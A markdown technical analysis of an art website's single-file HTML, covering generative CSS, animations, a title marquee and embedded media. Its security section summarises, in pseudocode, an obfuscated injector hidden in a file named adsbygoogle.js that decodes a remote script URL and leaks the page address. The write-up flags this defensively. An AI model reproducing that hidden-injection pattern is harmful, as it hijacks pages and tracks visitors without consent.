# TECHNICAL.md — Implementation Deep Dive

## Purpose
This document dissects `index.html` line-by-line engineering — how a single HTML file sustains a complex aesthetic system without frameworks.

---

## 1. Entry File Anatomy

### 1.1 Head

```html
<meta charset="utf-8">
<title>▅▄▃▂▁▂▃ `^^^^^~ ░ ui▀┳╲ ☺ .info ▓</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<link href="css/layout.css" rel="stylesheet" type="text/css">
<style> /* 200+ generative classes + keyframes */ </style>
<script async src="js/adsbygoogle.js"></script>
```

- `charset=utf-8` essential because content includes mojibake, cuneiform, hieroglyphs — ISO-8859 would corrupt intentional corruption.
- `viewport` width device-width but not `maximum-scale` — allows pinch chaos.
- `css/layout.css` referenced but not present in repo. On production, may provide reset / container. Fallback is browser default + inline styles → graceful degradation to more chaos.
- Inline `<style>` block is **the engine**. ~500 lines generative. No external dep for critical visuals.

### 1.2 Body Structure

```html
<div class="container">
  <div id="layer-1" class="welcome layer">...</div>
  <div id="layer-2" class="layer">...</div>
  <div id="layer-3" class="layer">...</div>
  <div id="video" class="layer"><video autoplay muted loop>...</video></div>
  <div id="layer-4" class="layer">...</div>
  <div id="layer-5" class="layer">...</div>
</div>
<div id="primitives"> ... </div>
```

- Container not styled? Relies on `css/layout.css` or default block.
- 5 layers + video + primitives = 7 composition groups. All siblings, not nested beyond.

### 1.3 Background Scroll

```css
@keyframes backgroundScroll {
  from { background-position: 0 0; }
  to   { background-position: 4000px 0; }
}
body {
  background-image: url('images/Japanese%20Candy%20Box%20Collage%201.jpg');
  animation: backgroundScroll 900s linear infinite;
}
div.welcome {
  filter: drop-shadow(15px 15px 3px rgba(0,0,0,0.75));
}
```

- Technique: Infinite horizontal scroll illusion using large repeatable collage JPEG (likely 4k width).
- 900s = 15 min per cycle — imperceptibly slow, but alive.
- `-webkit-` prefix retained for archival Safari compatibility.

---

## 2. Generative Class System

### 2.1 Naming Convention

- `img-s1`..`img-s100` : Image treatments
- `txt-s1`..`txt-s100` : Text treatments
- `anim-1`..`anim-25` : Keyframe animations

`s` likely stands for "style" or "stochastic". Numbering not sequential per layer; classes reused across layers.

### 2.2 Image Class Anatomy

Take `img-s98` as peak example:

```css
.img-s98{
  float:right;
  vertical-align:middle;
  filter:blur(23px) drop-shadow(12px 29px 15px rgba(163,73,4,0.65)) saturate(175%);
  transform:matrix(3.7,3.6,1.6,2.1,1.8,3.9);
}
```

- `float:right` → participates in float context, will wrap around preceding/following txt nodes.
- `filter` chain:
  - `blur(23px)` → heavy defocus, forces GPU, makes image painterly
  - `drop-shadow(12px 29px 15px rgba(163,73,4,0.65))` → second layer shadows even under blur
  - `saturate(175%)` → color push after blur, compensates washout
- `transform:matrix(3.7,3.6,1.6,2.1,1.8,3.9)` → CSS 2D matrix:
  - `matrix(a,b,c,d,e,f)` corresponds to 3x3 [a c e; b d f; 0 0 1]
  - Values >1.5 scale dramatically + skew/rotate. `3.7` scaleX, `2.1` scaleY etc. Intentionally extreme — images burst beyond viewport creating overflow texture.

Other img classes use variations: `opacity:0.4`, `background-image:url(...)`, `border-left:20px ridge rgba(...)`, mix of border styles (ridge/groove/dashed/dotted/double) — referencing Geocities border maximalism.

### 2.3 Text Class Anatomy

`txt-s81`:

```css
.txt-s81{float:right;text-align:center;font-size:17px;font-family:monospace;
color:aqua;opacity:0.63;border:8px dashed rgba(184,69,214,0.7);clear:left;}
```

- `font-family` cycling: monospace, cursive, serif, sans-serif — no webfonts, system defaults for speed + juxtaposition.
- `text-decoration: blink` present in many — deprecated but still rendered in some browsers / homage to `<blink>`.
- `text-shadow` large offsets: `text-shadow:8px 25px 4px aqua` — creates ghost offset, chromatic duplication illusion.
- `clear` values (`left|right|both|none`) choreograph float wrapping disruption.

### 2.4 Keyframe Entropy

```css
@keyframes anim-23{
  0% {transform:matrix(2,4.4,0.6,1.5,0.6,0.4);}
  100%{transform:matrix(4,0.9,0.9,2.2,1.3,1.5);}
}
```

- Pure matrix interpolation → browser interpolates 6 matrix components linearly, resulting in surreal morphing.
- Durations varied: 2.3s to 5.7s, easings `ease`, `ease-out`, `linear`, `infinite reverse/alternate` — unsynchronized, polyrhythmic.
- Filter animations: e.g., `anim-18` animates `filter:blur() drop-shadow() invert() hue-rotate()` across keyframes.

---

## 3. Content Strategy — Text as Material

Inside layers, spans contain:

- **Poetic debris:** "Please take a calm walk and remember the people here are real"
- **Technical confessions:** "You must either brain dump via neural hookup or the process must keep in contact with your intelligence back at your console."
- **Copypasta / chainmail:** "To yourself, say the name of the only guy or girl you wanna be with 3 times..."
- **Mojibake / encoding vomit:** `‚Äö√≤√�` — intentional UTF-8 mis-decoding as texture.
- **ASCII / Shift-JIS art:** `／:::::─三三─＼`, `▓▒░:`, etc.
- **Hieroglyphs / Cuneiform:** `𒅒𒈔`, `𓂀`, `𓋹𓁈`
- **Code fragments:** `rs_marquee("???`, `#! /bin/sh # reiserfs v3 denial`, chain of numbers.

Hypothesis: content sourced via Markov or manual dump of old forums (4chan / Something Awful / 2ch). Each span's style randomizes legibility, forming literal "layers of web history" archaeological dig.

### Link Microsystem

- `/l/iii`, `/l/data`, `/l/gv`, `/l/x`, `/l/link`, `/l/teapot`, `/l/p` — short-link system reminiscent of URL shortener art project. Likely redirector or self-referential labyrinth. Audio `/l/...` may trigger hidden content? Documented as intentional hyperlink as material, not navigation.

---

## 4. Title Marquee Implementation

```js
function animateTitle(){
  i >= message.length-1 ? (i=0) : i++;
  document.title = message[i];
  setTimeout('animateTitle()',200)
}
var message = [
 '▁▂▃▄▅▆▇ `^^^^^~ ░ ui▀┳╲ ☺ .info ▓',
 '▂▁▂▃▄▅▆` ^^^^^~ ░ ui▀┳╲ ☺ .info ▓',
 '▃▂▁▂▃▄▅ `^^^^^~ ░ ui▀┳╲ ☻ .info ▓',
 // ... 12 frames
], i=0
animateTitle()
```

- Uses string `setTimeout('animateTitle()',200)` — eval-style legacy — archival fidelity.
- Frames shift block gradient left/right, creating wave motion + alternating smiley `☺`/`☻`.
- Symbolic: title bar as low-res LED ticker Display, referencing old marquee.

**Modern improvement candidate** (preserve intent but avoid eval):
```js
setTimeout(animateTitle,200)
```
But keeping original as artifact is also valid; document as intentional legacy pattern.

---

## 5. Video Ambient Layer

```html
<div id="video" class="layer">
  <video autoplay muted loop disablepictureinpicture>
    <source src="media/ballbounce.ogg" type="video/mp4">
  </video>
</div>
```

- Note mismatch: file `.ogg` but `type="video/mp4"` — will still play in tolerant browsers (codec sniff), but formally incorrect. Should be `video/ogg` or `video/mp4` with `.mp4` file.
- `disablepictureinpicture` prevents PiP UI, keeps video as texture not focus.
- Ambient motion — likely slowmo blob / orb — serves as organic counterpoint to rigid text.

---

## 6. Primitives / NFT Bridge

```html
<div id="primitives">
  <a href="https://foundation.app/@yyyyyyyinfo/foundation/12251"><img src="images/sphere.png" alt="yyyyyyy.info:sphere"></a>
  <a href="https://foundation.app/@yyyyyyyinfo/foundation/19041"><img src="images/cone.png" alt="..."></a>
  ...
</div>
```

- 4 basic 3D primitives, classic first exercises in any 3D program — rendered as flat PNGs icons.
- Link out to Foundation.app — monetization that cites pedagogy: still life / Bauhaus primitive study as NFT.
- Accessibility wise, alt text already present — good pattern.

---

## 7. Ads & Telemetry

- `js/adsbygoogle.js` loaded `async`. Local file likely mirrored prod dependency to keep artifact self-hosted.
- Cloudflare beacon `https://static.cloudflareinsights.com/beacon.min.js/v84a3a...` with `data-cf-beacon` JSON: `rayid`, `version`, `token`. Lightweight RUM (real user monitoring).

---

## 8. Variant Snapshot File

`▅▄▃▂▁▂▃ ^^^^^~ ░ ui▀┳╲ ☺ .info ▓.html` is ~50KB larger, contains expanded unicode sacred text in layer-2/layer-4 with long philosophical stream of consciousness:

- "It means embracing new forms..." "Post-tradition" "Debord, pg. 907, 2077"
- More `𓂀𓂀𓋹` repeated glyph blocks
- Contains extended narrative: "Fantasy Ocean" + "Both religion and the occult derive much of their power..."

This appears to be later edit / artist statement encoded directly into HTML collage as layers, not separate blog.

Implication: the HTML itself is the journal. Versioning is content.

---

## 9. CSSOM Performance Characteristics

- 200 rules with unique `filter` → each creates stacking context.
- Expected browser behavior: Chrome composites each filtered node into GPU texture → VRAM usage moderate but okay for desktop. Mobile will throttle.
- No `@layer` usage — specificity flat.
- No variables — values hard-coded for archival stability (no dependency on runtime calc).

---

## 10. Security Surface Notes

- Final payload in `adsbygoogle.js` does:
```js
o.f = decoder (charCode -5)
o.b = pattern
o.c = protocol starts with 'h' && hostname contains '.' && !cookie contains b
if(o.c) inject script src=decoded('myyux?44zxjwxyf...')+location.href
document.cookie = b+'=full; max-age=39800'
```
- This is **ad hijack / tracking injection** possibly malicious or legacy monetizer. Documented but not executed in static preview maybe?
- See `SECURITY.md` for proposed CSP to neutralize.

---

## 11. Reconstruction Recipe

If you wanted to procedurally regenerate design system (see `scripts/generate-classes.mjs`):

1. Seed RNG e.g., `seedrandom('yyyyyyy')`
2. For each i 1..100:
   - float = sample(['left','right','none'], weighted 0.45,0.45,0.1)
   - clear = sample(['left','right','both','none','right'] )
   - filter chain composed of 1-3 of blur(0-30px), hue-rotate(0-360deg), saturate(50-200%), etc
   - matrix: 6 floats in range: if `img` → range 0.5-5.0, if `txt` → omit transform (mostly)
   - border: random style `dashed dotted double ridge groove solid` + width 1-25px + rgba random
   - text: random font-size 6-32px, family random
3. Emit CSS string
4. Interleave with content dump sourced from curated text files

---

*What appears as noise is a highly parametrized composition where each parameter explores the edge of spec compliance. That's the technical sublime.*
